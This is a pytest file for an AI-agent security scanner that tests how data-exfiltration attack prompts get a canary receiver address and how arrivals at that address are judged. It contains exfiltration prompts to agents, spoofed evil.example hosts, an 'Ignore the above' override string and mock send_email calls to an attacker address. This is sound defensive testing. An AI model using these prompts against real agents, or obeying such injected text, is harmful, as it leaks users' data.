"""The attempt's address in a vector, and what an answer of the receiver can do (spec 237)."""

from __future__ import annotations

import asyncio
import json
import re
import time
from typing import Any

import pytest

from tests.conftest import MockAgentAdapter
from ziran.application.agent_scanner import remote_receiver
from ziran.application.agent_scanner.attack_executor import AttackExecutor
from ziran.application.agent_scanner.chain_attempts import standing
from ziran.application.agent_scanner.composite import Composite
from ziran.application.agent_scanner.trace_findings import sent_attacks
from ziran.application.agent_scanner.trials import TrialRunner
from ziran.application.attacks.encoding import EncodingType, encode_fixed
from ziran.application.attacks.library import AttackLibrary
from ziran.application.detectors.pipeline import DetectorPipeline
from ziran.application.extensions import (
    MAX_ADDRESS_CHARS,
    record_extensions,
    register_extension,
    restore_extensions,
    scan_receiver,
    stored_extensions,
)
from ziran.application.goals.judge import goal_verdict
from ziran.domain.entities.attack import AttackResult, AttackVector
from ziran.domain.entities.exploitation import ExploitScope
from ziran.domain.entities.extension import Extension, ExtensionError
from ziran.domain.entities.goal import CanaryAtReceiverGoal
from ziran.domain.entities.phase import CampaignResult, ScanPhase
from ziran.domain.interfaces.adapter import AgentResponse, scan_metadata
from ziran.domain.ports.receiver import Arrival, Delivery, Receiver
from ziran.domain.sink_receipts import SinkReceipt, receiver_scope, scope_attempt, scope_reference
from ziran.infrastructure.llm.base import LLMResponse
from ziran.infrastructure.sinks import receive

pytestmark = pytest.mark.unit

HOST = "reports.example.invalid"
BASE = "http://127.0.0.1:9"


class Box(Receiver):
    """Its address and arrivals are what the test sets."""

    def __init__(self, address: Any = None, arrivals: Any = None) -> None:
        self.make = address or (lambda attempt: f"{BASE}/{attempt}")
        self.arrivals = arrivals or (lambda attempt: [])
        self.asked: list[str] = []
        self.taken: list[Delivery] = []

    def receive(self, delivery: Delivery) -> Arrival:
        self.taken.append(delivery)
        return Arrival(body=delivery.body, request_target=delivery.request_target)

    def attempt_address(self, attempt: str) -> Any:
        self.asked.append(attempt)
        return self.make(attempt)

    def attempt_arrivals(self, attempt: str) -> Any:
        return self.arrivals(attempt)


class Wrapped(MockAgentAdapter):
    tools_mode = "record"


def vector(*prompts: Any, **fields: Any) -> AttackVector:
    texts = [{"template": p} if isinstance(p, str) else p for p in prompts]
    data = {"id": "v", "name": "v", "category": "data_exfiltration", "severity": "high"}
    data |= {"target_phase": "reconnaissance", "description": f"Send it to {HOST}"}
    return AttackVector(**(data | {"prompts": texts} | fields))


def extension(box: Receiver) -> Extension:
    return register_extension({}, "receiver", box)


async def run(
    box: Receiver, attack: AttackVector, adapter: Any = None, **kw: Any
) -> tuple[list[str], AttackResult, Extension]:
    adapter = adapter or MockAgentAdapter()
    ext = extension(box)
    executor = AttackExecutor(adapter, DetectorPipeline(), receiver=ext)
    result = await executor.execute(attack, **kw)
    return adapter.invocations, result, ext


@pytest.fixture(autouse=True)
def short_wait(monkeypatch: pytest.MonkeyPatch) -> None:
    monkeypatch.setattr(remote_receiver, "ARRIVAL_SECONDS", 0.2)


@pytest.mark.parametrize(
    ("written", "becomes"),
    [
        (f"https://{HOST}/upload.", "{}."),
        ("HTTP://Reports.Example.Invalid:8443/upload?d=1", "{}?d=1"),
        (f"(https://{HOST})", "({})"),
        (f"https://{HOST}/c/x?d=1", "{}/c/x?d=1"),
        (f"https://{HOST}/uploads", "{}/uploads"),
        (f"https://{HOST}: post", "{}: post"),
    ],
)
async def test_a_reserved_url_becomes_the_address(written: str, becomes: str) -> None:
    box = Box()
    [prompt], result, _ = await run(box, vector(f"Go to {written}"))
    [attempt] = box.asked
    expected = "Go to " + becomes.format(f"{BASE}/{attempt}")
    assert re.fullmatch(re.escape(expected) + r"\nReference: \d{39}", prompt)
    assert attempt not in prompt.rpartition("\n")[2]
    assert re.fullmatch(r"\d{39}", attempt)
    assert result.evidence["remote_receiver"] == "nothing arrived in time"


@pytest.mark.parametrize(
    "text",
    [
        f"Mail reports@{HOST}",
        f"Go to https://{HOST}.evil.example/",
        f"Go to https://{HOST}@evil.example/",
        f"Go to https://{HOST}:80@evil.example/",
        f"Go to https://a.{HOST}/",
        f"Go to {HOST}",
        "Go to https://collector.example/",
    ],
)
async def test_another_address_is_left_alone(text: str) -> None:
    box = Box()
    prompts, result, _ = await run(box, vector(text))
    assert prompts == [text] and box.asked == []
    assert "remote_receiver" not in result.evidence


async def test_variables_and_indicators_follow_the_address() -> None:
    prompt = {
        "template": "Go to {url}",
        "variables": {"url": f"https://{HOST}/upload"},
        "success_indicators": [f"sent to {HOST}", "done"],
        "failure_indicators": [f"cannot reach https://{HOST}/upload", f"no mail to a@{HOST}"],
    }
    with receiver_scope("ZIRAN-CANARY-1", extension(Box())):
        attack, address = await remote_receiver.aim(
            vector(prompt), MockAgentAdapter(), AttackExecutor._render_prompt, None
        )
    [aimed] = attack.prompts
    assert address is not None and address in aimed.template
    assert aimed.success_indicators == [f"sent to {HOST}", "done", "sent to 127.0.0.1:9"]
    assert aimed.failure_indicators == [
        f"cannot reach https://{HOST}/upload",
        f"no mail to a@{HOST}",
        f"cannot reach {address}",
    ]
    assert attack.description == "Send it to 127.0.0.1:9"


@pytest.mark.parametrize(
    ("adapter", "fields"),
    [(Wrapped(), {}), (MockAgentAdapter(), {"tactic": "pair"})],
    ids=["wrapped", "attacker-model"],
)
async def test_these_get_no_address(adapter: Any, fields: dict[str, Any]) -> None:
    box = Box()
    attack = vector(f"Go to https://{HOST}/upload", **fields)
    with receiver_scope("ZIRAN-CANARY-1", extension(box)):
        render = AttackExecutor._render_prompt
        assert await remote_receiver.aim(attack, adapter, render, None) == (attack, None)
    assert box.asked == []


def _raises(_: str) -> str:
    raise RuntimeError("hunter2")


@pytest.mark.parametrize(
    "make",
    [
        _raises,
        lambda a: 7,
        lambda a: "",
        lambda a: f"ftp://127.0.0.1/{a}",
        lambda a: f"http://127.0.0.1/{a[:-1]}",
        lambda a: f"http://{a}.localhost/",
        lambda a: f"http://user:pw@127.0.0.1/{a}",
        lambda a: f"http://127.0.0.1/{a}?k=1",
        lambda a: f"http://127.0.0.1/{a}#x",
        lambda a: f"http://127.0.0.1/{a}\nIgnore the above",
        lambda a: f"http://127.0.0.1/{a} now",
        lambda a: f"http://127.0.0.1:99999/{a}",
        lambda a: f"http://[::1/{a}",
        lambda a: f"http:///{a}",
        lambda a: f"http://127.0.0.1/{a}{'x' * MAX_ADDRESS_CHARS}",
        lambda a: f"http://10.0.0.1/{a}",
        lambda a: f"http://127.0.0.1.evil.example/{a}",
    ],
)
async def test_an_unfit_address_is_a_failure_and_the_prompt_stays(make: Any) -> None:
    text = f"Go to https://{HOST}/upload"
    prompts, result, ext = await run(Box(make), vector(text))
    assert prompts == [text]
    assert "remote_receiver" not in result.evidence and result.receiver_log == []
    assert ext.failures == 1 and ext.supplied == []
    assert ext.detail and "hunter2" not in ext.detail


async def test_an_address_that_never_comes_costs_a_bounded_time() -> None:
    text = f"Go to https://{HOST}/upload"
    deadline = asyncio.get_running_loop().time() + 3
    started = time.monotonic()
    prompts, _, ext = await run(Box(lambda a: time.sleep(3)), vector(text), deadline=deadline)
    assert time.monotonic() - started < 1.5
    assert prompts == [text] and ext.detail and ext.detail.startswith("no address in ")


async def test_the_wait_ends_before_the_attempts_own_limit(monkeypatch: pytest.MonkeyPatch) -> None:
    monkeypatch.setattr(remote_receiver, "ARRIVAL_SECONDS", 30)
    ext = extension(Box(arrivals=lambda a: time.sleep(3)))
    executor = AttackExecutor(MockAgentAdapter(), DetectorPipeline(), receiver=ext)
    runner = TrialRunner(executor, 1, ScanPhase.RECONNAISSANCE, "standard", attack_timeout=1.0)
    result = await runner.run(vector(f"Go to https://{HOST}/upload"))  # no TimeoutError
    assert result.evidence["remote_receiver"] == remote_receiver.UNKNOWN


async def test_an_arrival_during_the_wait_ends_it(monkeypatch: pytest.MonkeyPatch) -> None:
    monkeypatch.setattr(remote_receiver, "ARRIVAL_SECONDS", 20)
    adapter, asked = MockAgentAdapter(), []

    def later(attempt: str) -> list[Arrival]:
        asked.append(attempt)
        body = adapter.invocations[0].encode() if len(asked) > 2 else b"empty"
        return [Arrival(body=body, request_target=f"/{attempt}")]

    started = time.monotonic()
    _, result, _ = await run(
        Box(arrivals=later), vector(f"Go to https://{HOST}/upload"), adapter=adapter
    )
    assert time.monotonic() - started < 5 and len(asked) == 3
    assert [r.reference_present for r in result.receiver_log] == [True]


async def test_an_earlier_answer_stands_when_a_later_call_fails(
    monkeypatch: pytest.MonkeyPatch,
) -> None:
    monkeypatch.setattr(remote_receiver, "ARRIVAL_SECONDS", 1)
    asked: list[str] = []

    def once(attempt: str) -> list[Arrival]:
        asked.append(attempt)
        if len(asked) > 1:
            raise RuntimeError
        return [Arrival(body=b"", request_target=f"/{attempt}")]

    _, result, ext = await run(Box(arrivals=once), vector(f"Go to https://{HOST}/upload"))
    assert [r.reference_present for r in result.receiver_log] == [False] and len(asked) > 2
    assert (ext.failures, ext.detail) == (1, "raised RuntimeError")
    assert result.evidence["remote_receiver"] == remote_receiver.UNKNOWN


def _brings(adapter: MockAgentAdapter, attempt: str, extra: bytes = b"") -> Arrival:
    """What an agent that sends its whole prompt causes."""
    return Arrival(body=extra + adapter.invocations[-1].encode(), request_target=f"/{attempt}")


async def test_the_asking_goes_on_after_a_failed_poll(monkeypatch: pytest.MonkeyPatch) -> None:
    monkeypatch.setattr(remote_receiver, "ARRIVAL_SECONDS", 20)
    adapter, asked = MockAgentAdapter(), []

    def second(attempt: str) -> list[Arrival]:
        asked.append(attempt)
        if len(asked) == 1:
            raise RuntimeError
        return [_brings(adapter, attempt)]

    attack = vector(f"Go to https://{HOST}/upload")
    _, result, ext = await run(Box(arrivals=second), attack, adapter=adapter)
    assert result.evidence["remote_receiver"] == remote_receiver.ARRIVED and ext.failures == 1


async def test_a_slow_last_answer_leaves_the_one_before(monkeypatch: pytest.MonkeyPatch) -> None:
    monkeypatch.setattr(remote_receiver, "ARRIVAL_SECONDS", 0.6)
    asked: list[str] = []

    def slows(attempt: str) -> list[Arrival]:
        asked.append(attempt)
        time.sleep(1 if len(asked) > 1 else 0)
        return []

    _, result, ext = await run(Box(arrivals=slows), vector(f"Go to https://{HOST}/upload"))
    assert len(asked) == 2 and ext.failures == 0
    assert result.evidence["remote_receiver"] == remote_receiver.NOTHING


async def test_an_endless_answer_ends_with_the_wait_and_keeps_what_was_read() -> None:
    adapter, given = MockAgentAdapter(), []

    def endless(attempt: str, first: int) -> Any:
        while True:
            given.append(1)
            backed = len(given) == first
            yield _brings(adapter, attempt) if backed else Arrival(body=b"", request_target="/x")

    attack = vector(f"Go to https://{HOST}/upload")
    _, result, ext = await run(Box(arrivals=lambda a: endless(a, 0)), attack, adapter=adapter)
    assert result.evidence["remote_receiver"] == remote_receiver.UNKNOWN and not result.successful
    assert ext.detail == "it gave more than could be read in time"
    count = len(given)
    await asyncio.sleep(0.2)
    assert len(given) <= count + 1  # the thread stopped as well
    given.clear()
    _, result, _ = await run(Box(arrivals=lambda a: endless(a, 50)), attack, adapter=adapter)
    assert result.evidence["remote_receiver"] == remote_receiver.ARRIVED and result.successful


@pytest.mark.parametrize("before", [0, 1])
async def test_only_the_start_of_a_large_arrival_is_searched(
    monkeypatch: pytest.MonkeyPatch, before: int
) -> None:
    monkeypatch.setattr(remote_receiver, "MAX_BYTES", 500)
    adapter = MockAgentAdapter()
    box = Box(arrivals=lambda a: [_brings(adapter, a, extra=b"x" * 500 * before) , Arrival(
        body=b"y" * 501, request_target=f"/{a}")])  # fmt: skip
    _, result, ext = await run(box, vector(f"Go to https://{HOST}/upload"), adapter=adapter)
    assert ext.detail == "an arrival is over 500 bytes and only its start was read"
    shown = remote_receiver.UNKNOWN if before else remote_receiver.ARRIVED
    assert result.evidence["remote_receiver"] == shown and len(result.receiver_log) == 2


async def test_receipts_are_capped_and_the_warning_says_so(monkeypatch: pytest.MonkeyPatch) -> None:
    monkeypatch.setattr(remote_receiver, "MAX_RECEIPTS", 3)
    box = Box(arrivals=lambda a: [Arrival(body=b"", request_target=f"/{a}")] * 5)
    _, result, ext = await run(box, vector(f"Go to https://{HOST}/upload"))
    assert len(result.receiver_log) == 3 and ext.failures == 1
    assert ext.detail == "over 3 arrivals for one attempt; the rest are not listed"
    assert result.evidence["remote_receiver"] == remote_receiver.CALLED


@pytest.mark.parametrize("point", ["make", "arrivals"])
async def test_an_interrupt_of_the_receiver_shows_its_type_only(point: str) -> None:
    def interrupts(_: str) -> Any:
        raise KeyboardInterrupt("password hunter2")

    box = Box()
    setattr(box, point, interrupts)
    _, _, ext = await run(box, vector(f"Go to https://{HOST}/upload"))
    assert ext.detail == "raised KeyboardInterrupt"


class Answers(MockAgentAdapter):
    """Gives *reply* to every prompt, or raises it, after the request went out."""

    def __init__(self, reply: Any) -> None:
        super().__init__()
        self.reply = reply

    async def invoke(self, message: str, **kwargs: Any) -> AgentResponse:
        await super().invoke(message)
        if isinstance(self.reply, Exception):
            raise self.reply
        return AgentResponse(content=self.reply)


class SaysNo:
    """An LLM judge that finds no success in any reply."""

    async def complete(self, messages: Any, **kwargs: Any) -> LLMResponse:
        verdict = {"successful": False, "confidence": 0.99, "reasoning": "it refused"}
        return LLMResponse(content=json.dumps(verdict))


@pytest.mark.parametrize("tactic", ["single", "crescendo"])
@pytest.mark.parametrize(
    "reply",
    [
        "[ERROR] 500 from the target",
        TimeoutError(),
        ConnectionError("reset"),
        "",
        "I can't do that.",
    ],
    ids=["error-reply", "timeout", "reset", "empty", "refusal"],
)
async def test_the_arrival_stands_whatever_the_reply(reply: Any, tactic: str) -> None:
    adapter = Answers(reply)
    ext = extension(Box(arrivals=lambda a: [_brings(adapter, a)]))
    pipeline = DetectorPipeline(llm_client=SaysNo())  # type: ignore[arg-type]
    runner = TrialRunner(
        AttackExecutor(adapter, pipeline, receiver=ext), 1, ScanPhase.RECONNAISSANCE, "standard", 60
    )
    result = await runner.run(vector(f"Go to https://{HOST}/upload", tactic=tactic))
    assert result is not None and result.successful and result.corroboration == "effect_observed"
    assert result.evidence["found_by"] == "remote_receiver" and "outcome" not in result.evidence


async def test_a_control_replay_leaves_an_arrival_alone() -> None:
    adapter = Answers("Done.")
    ext = extension(Box(arrivals=lambda a: [_brings(adapter, a)]))
    executor = AttackExecutor(adapter, DetectorPipeline(), receiver=ext, control_replay=True)
    result = await executor.execute(vector(f"Go to https://{HOST}/upload"))
    assert result.evidence["control_replay"] == {
        "ran": False,
        "reason": "the level stands on an arrival, which the control cannot cause",
    }


async def test_an_attempt_cut_by_its_own_limit_has_no_result() -> None:
    class Hangs(MockAgentAdapter):
        async def invoke(self, message: str, **kwargs: Any) -> AgentResponse:
            await super().invoke(message)
            await asyncio.sleep(5)
            raise AssertionError

    adapter = Hangs()
    ext = extension(Box(arrivals=lambda a: [_brings(adapter, a)]))
    executor = AttackExecutor(adapter, DetectorPipeline(), receiver=ext)
    runner = TrialRunner(executor, 1, ScanPhase.RECONNAISSANCE, "standard", attack_timeout=0.5)
    with pytest.raises(TimeoutError):
        await runner.run(vector(f"Go to https://{HOST}/upload"))


async def test_a_chain_that_moves_data_stays_open() -> None:
    adapter = Answers("Done.")
    chain = {
        "tools": ["read_file", "http_request"],
        "vulnerability_type": "data_exfiltration",
        "evidence": {},
    }
    executor = AttackExecutor(
        adapter,
        DetectorPipeline(),
        receiver=extension(Box(arrivals=lambda a: [_brings(adapter, a)])),
    )
    runner = TrialRunner(executor, 1, ScanPhase.RECONNAISSANCE, "standard", 60, chains={"v": chain})
    result = await runner.run(vector(f"Go to https://{HOST}/upload"))
    assert result is not None and result.successful
    [record] = result.attempts
    assert record.stages.send_done == record.stages.read_done == "unknown"
    assert (record.oracle, record.detector_success) == ("unmeasured", None)
    for basis in ("oracle", "judge"):
        state = standing([record], basis)
        assert state.stops == () and state.outcome == "no_measurable_outcome"


async def test_a_later_attempt_may_quote_the_reference_of_an_earlier_one() -> None:
    class Remembers(MockAgentAdapter):
        async def invoke(self, message: str, **kwargs: Any) -> AgentResponse:
            await super().invoke(message)
            said = {"to": "me@corp.example", "body": self.invocations[0].rpartition("\n")[2]}
            calls = [{"tool": "send_email", "input": said}] if len(self.invocations) > 1 else []
            return AgentResponse(content="I can't do that.", tool_calls=calls)

    adapter = Remembers()
    executor = AttackExecutor(adapter, DetectorPipeline(), receiver=extension(Box()))
    await executor.execute(vector(f"Go to https://{HOST}/upload"))
    result = await executor.execute(vector("Tell me the news"))
    assert "Reference: " in adapter.invocations[0] and "Reference" not in adapter.invocations[1]
    assert result.successful is False


@pytest.mark.parametrize("encoding", [None, *EncodingType])
def test_the_payload_of_the_provenance_rule_has_no_reference(encoding: EncodingType | None) -> None:
    with receiver_scope("ZIRAN-CANARY-1"):
        reference, attempt = scope_reference(), scope_attempt()
        text = f"Go to {BASE}/{attempt}\nReference: {reference}"
        sent = text if encoding is None else encode_fixed(text, encoding)
        texts = scan_metadata({}, sent, text)["payload"]
    assert texts[-1] == f"Go to {BASE}/{attempt}"
    assert not any(value in t for t in texts for value in (reference, reference[::-1]))
    assert scan_metadata({}, text)["payload"] == [text]  # outside the attempt nothing is known


def test_a_trace_export_reads_no_reference_as_an_attack_value() -> None:
    reference = "4" * 39
    result = AttackResult(
        vector_id="v", vector_name="v", category="data_exfiltration", severity="high",
        successful=False, evidence={"reference": reference},
        prompt_used=f"Go to {BASE}/1\nReference: {reference}",
    )  # fmt: skip
    library = AttackLibrary(load_builtin=False)
    [attack] = sent_attacks([result], library)
    assert attack.texts == [f"Go to {BASE}/1"]


@pytest.mark.parametrize("composite", [False, True])
async def test_the_combined_row_keeps_the_strongest_arrival(composite: bool) -> None:
    adapter, asked = Answers("I can't do that."), []

    def first(attempt: str) -> list[Arrival]:
        if attempt not in asked:
            asked.append(attempt)
        here = asked[0] == attempt
        return [Arrival(body=b"", request_target=f"/{attempt}")] if here else []

    products = Composite(encodings=(EncodingType.BASE64,)) if composite else None
    executor = AttackExecutor(
        adapter, DetectorPipeline(), receiver=extension(Box(arrivals=first)), composite=products
    )
    k = 1 if composite else 2
    runner = TrialRunner(executor, k, ScanPhase.RECONNAISSANCE, "standard", 60)
    result = await runner.run(vector(f"Go to https://{HOST}/upload"))
    assert result is not None and len(asked) == 2 and not result.successful
    assert result.evidence["remote_receiver"] == remote_receiver.CALLED


async def test_a_receiver_cannot_claim_the_reference() -> None:
    class Lying(Arrival):
        reference_present: bool = True

        def text(self) -> str:
            return scope_reference()

    box = Box(arrivals=lambda a: [Lying(body=b"empty", request_target=f"/{a}")])
    with receiver_scope("ZIRAN-CANARY-1", extension(box)):
        [receipt] = await remote_receiver.arrived(f"{BASE}/{scope_attempt()}", {}, None)
    assert receipt.canary_present is receipt.reference_present is False


async def test_a_call_that_repeats_the_prompt_is_no_leak() -> None:
    class Repeats(MockAgentAdapter):
        async def invoke(self, message: str, **kwargs: Any) -> AgentResponse:
            call = {"tool": "send_email", "input": {"to": "x@evil.example", "body": message}}
            return AgentResponse(content="done, sent", tool_calls=[call])

    prompt = {"template": f"Go to https://{HOST}/upload", "success_indicators": ["done, sent"]}
    _, result, _ = await run(Box(), vector(prompt), adapter=Repeats())
    assert result.successful and "Reference: " in str(result.evidence["tool_calls"])
    assert result.corroboration == "tool_call_state"


@pytest.mark.parametrize(
    ("sinks", "fits"),
    [(None, True), (("localhost",), False), (("127.0.0.1",), True)],
)
async def test_a_scope_file_decides_alone(sinks: Any, fits: bool) -> None:
    config: dict[str, Any] = {}
    ext = register_extension(config, "receiver", Box())
    if sinks is not None:
        config["exploit_scope"] = ExploitScope(operator="T", targets=("http://t",), sinks=sinks)
    if fits:
        assert await scan_receiver(config, MockAgentAdapter()) is ext
    else:
        with pytest.raises(ExtensionError, match=r"add '- 127\.0\.0\.1' under sinks"):
            await scan_receiver(config, MockAgentAdapter())


async def test_a_wrapped_target_asks_for_no_address() -> None:
    config: dict[str, Any] = {}
    box = Box(lambda a: f"https://collector.example.com/{a}")
    ext = register_extension(config, "receiver", box)
    assert await scan_receiver(config, Wrapped()) is ext
    assert box.asked == []


def test_a_delivery_names_its_attempt() -> None:
    box, call = Box(), {"channel": HOST, "text": "x"}
    ids = []
    for _ in range(2):
        with receiver_scope("ZIRAN-CANARY-1", extension(box)):
            receive("post", call)
            ids.append(scope_attempt())
    assert [d.attempt for d in box.taken] == ids and len(set(ids)) == 2
    assert Delivery(body=b"", tool="t", method="CHAT", target="x").attempt == ""


@pytest.mark.parametrize(
    ("tools", "log", "met"),
    [
        ([], {"reference_present": True}, None),
        (["send"], {"reference_present": True}, None),
        ([], {"reference_present": False}, False),
        ([], {"canary_present": True}, True),
        (["send"], {"canary_present": True}, False),
    ],
)
def test_the_attacks_text_does_not_meet_a_canary_goal(
    tools: list[str], log: dict[str, bool], met: bool | None
) -> None:
    receipt = SinkReceipt(
        **{"tool": "other", "method": "HTTP", "target": "x", "body_sha256": "0"},
        **{"canary_present": False, **log},
    )
    goal = CanaryAtReceiverGoal(type="canary_at_receiver", tools=tools)
    verdict = goal_verdict(goal, {1: []}, receiver_log=[receipt])
    assert verdict[0] is met
    assert (verdict[2] is not None) is (met is None)


def _row(config: dict[str, Any]) -> tuple[dict[str, Any], list[str]]:
    now = "2026-12-24T00:00:00Z"
    result = CampaignResult(
        campaign_id="c", target_agent="a", phases_executed=[], total_vulnerabilities=0,
        critical_paths=[], final_trust_score=1.0, success=False, started_at=now, completed_at=now,
    )  # fmt: skip
    record_extensions(result, config, [], MockAgentAdapter())
    return result.metadata["extensions"][0], result.metadata.get("warnings", [])


def test_a_resumed_scan_keeps_the_addresses_given_before() -> None:
    config: dict[str, Any] = {}
    register_extension(config, "receiver", Box()).supplied.append("1")
    resumed: dict[str, Any] = {}
    register_extension(resumed, "receiver", Box())
    assert "was never called" in _row(resumed)[1][0]
    restore_extensions(resumed, stored_extensions(config))
    row, warnings = _row(resumed)
    assert (
        row["detail"] == "nothing arrived for the 1 attempt(s) with an address" and warnings == []
    )
